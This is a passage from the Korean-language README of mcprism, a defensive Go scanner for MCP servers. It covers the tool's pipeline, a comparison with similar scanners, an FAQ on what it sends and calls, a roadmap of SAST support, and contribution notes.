  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism은 기능을 나열만 하므로 분석에 부작용이 없습니다. 포함된 데모 서버(`examples/testserver`)는 위험한 동작을 시뮬레이션만 하고 실제로 수행하지 않습니다. 패키지 구성과 데이터 흐름은 [docs/ARCHITECTURE.md](../ARCHITECTURE.md)에 설명되어 있습니다.

## 비교

공개된 프로젝트 설명에 기반합니다(기능은 바뀔 수 있음):

| | **mcprism** | mcp-scan | mcp-audit | 수동 검토 |
|---|---|---|---|---|
| 언어 / 런타임 | Go, 단일 바이너리 | Python | Python/Node | — |
| 설치/런타임 의존성 없음 | ✅ | ❌ | ❌ | — |
| 정적 구성 검토 | ✅ | ✅ | 일부 | ❌ |
| 라이브 기능 나열 | ✅ | 일부 | 일부 | ❌ |
| 소스 코드 SAST(핸들러-싱크 테인트) | ✅ | ❌ | ❌ | ❌ |
| 도구 포이즈닝 탐지 | ✅ | ✅ | 일부 | ❌ |
| 기능 조합 모델링 | ✅ | ❌ | ❌ | ❌ |
| 정책 as 코드(허용/거부/격리) | ✅ | ❌ | ❌ | ❌ |
| JUnit / CycloneDX / CSV 출력 | ✅ | ❌ | ❌ | ❌ |
| 재귀·다중 대상 스캔 | ✅ | 일부 | ❌ | ❌ |
| SARIF + CI 종료 코드 | ✅ | ✅ | ❌ | ❌ |
| 로컬 구성·코드 스캔은 오프라인, LLM 없음 | ✅ | ✅ | 일부 | ✅ |
| 크로스 플랫폼 | ✅ | 일부 | 일부 | — |

## 자주 묻는 질문

**mcprism이 제 도구를 호출하나요?**
아니요. MCP 초기화와 나열 호출만 수행합니다. 도구를 호출하지 않고 서버를 통해 파일을 열지 않으며 프롬프트를 보내지 않습니다.

**데이터를 어디론가 보내나요?**
원격 측정은 없으며 로컬 구성이나 보고서를 업로드하지 않습니다. Registry 명령은 검색어 또는 서버 이름을 공식 MCP Registry에 보내 공개 메타데이터를 가져옵니다. `registry audit`는 검색어를 보내 일치하는 항목의 공개 메타데이터를 한꺼번에 가져옵니다. 그 밖의 정적 스캔은 연결하지 않습니다. 라이브 스캔(`scan --dynamic` / `vet --probe`)은 지정한 서버에 연결합니다.

**mcp-scan, mcp-audit과의 차이는?**
그것들은 Python이나 Node로 돌고 구성이나 포이즈닝에 집중합니다. mcprism은 Go 단일 바이너리이고 기능 조합을 모델링하며 정책 as 코드를 실행하고 SARIF 외에 JUnit, CycloneDX, CSV를 내보냅니다. [비교 표](#비교)를 보세요.

**내 환경에서 거짓 양성입니다. 어떻게 하나요?**
가능하면 근본 문제를 고치고, 아니면 이유와 만료일로 억제하세요. 억제된 항목은 계속 보이고 만료되면 저절로 돌아옵니다. [docs/POLICIES.md](../POLICIES.md) 참조.

**보고서가 깨끗하면 서버가 안전한가요?**
아니요. mcprism은 알려지고 관측 가능한 위험을 보고할 뿐 서버가 안전함을 증명할 수 없으므로 신뢰할 수 있는 서버만 실행하세요.

## 로드맵

- [ ] MCP 사양이 발전함에 따라 더 많은 규칙과 더 적은 거짓 양성
- [x] MCP 레지스트리 / 마켓플레이스 스캔
- [x] 정책 파일의 사용자 정의 정규식 검사
- [x] pre-commit 훅
- [x] SARIF 출력을 지원하는 GitHub Actions 연동
- [x] 워크스페이스 검사용 VS Code 확장
- [x] JetBrains 에디터 통합
- [x] Scoop 패키지
- [x] WinGet 패키지
- [x] Homebrew formula
- [x] Nix 패키지
- [x] `rmcp` 도구 Rust SAST
- [x] 공식 C# SDK `[McpServerTool]` 메서드의 초기 SAST 지원
- [x] 구체 타입 호출을 통한 고유한 C# helper의 파일 간 추적
- [x] Kotlin SDK `server.addTool` 콜백과 동일 파일 및 import 경로의 제한된 helper 체인
- [x] Swift SDK `withMethodHandler(CallTool.self)` 도구 handler의 초기 SAST
- [x] Swift Package Manager target 검사에서 고유한 최상위 helper를 파일 간 추적
- [ ] 동적 디스패치, 반환값, 복잡한 객체 그래프까지 데이터 흐름 분석을 확장합니다. 현재 파일 간 및 helper 추적은 범위와 언어별 제한이 있습니다. [자세히](../SAST.md)
- [ ] 라이브 탐색용 내장 샌드박스 래퍼

## 기여하기

이슈와 PR을 환영합니다. 좋은 규칙 기여는 신호가 분명하고 결정론적이며 거짓 양성률이 낮은 검사입니다. `internal/rules` 아래에 추가하고 OWASP MCP 위험에 매핑한 뒤 테스트를 포함하세요. 코드 구성은 [docs/ARCHITECTURE.md](../ARCHITECTURE.md)에 있습니다. PR을 열기 전에 `go vet ./... && go test ./...`을 실행하세요.

질문이나 사용 경험 공유는 [GitHub Discussions](https://github.com/HUA503/mcprism/discussions)에서 할 수 있습니다.

## 라이선스

[MIT](../../LICENSE) © mcprism contributors.

mcprism은 방어 도구입니다. 위험을 보고할 뿐 서버가 안전함을 증명하지 못하며, 보고서가 깨끗하다고 해서 이해하지 못하는 서버를 신뢰할 이유는 되지 않습니다.

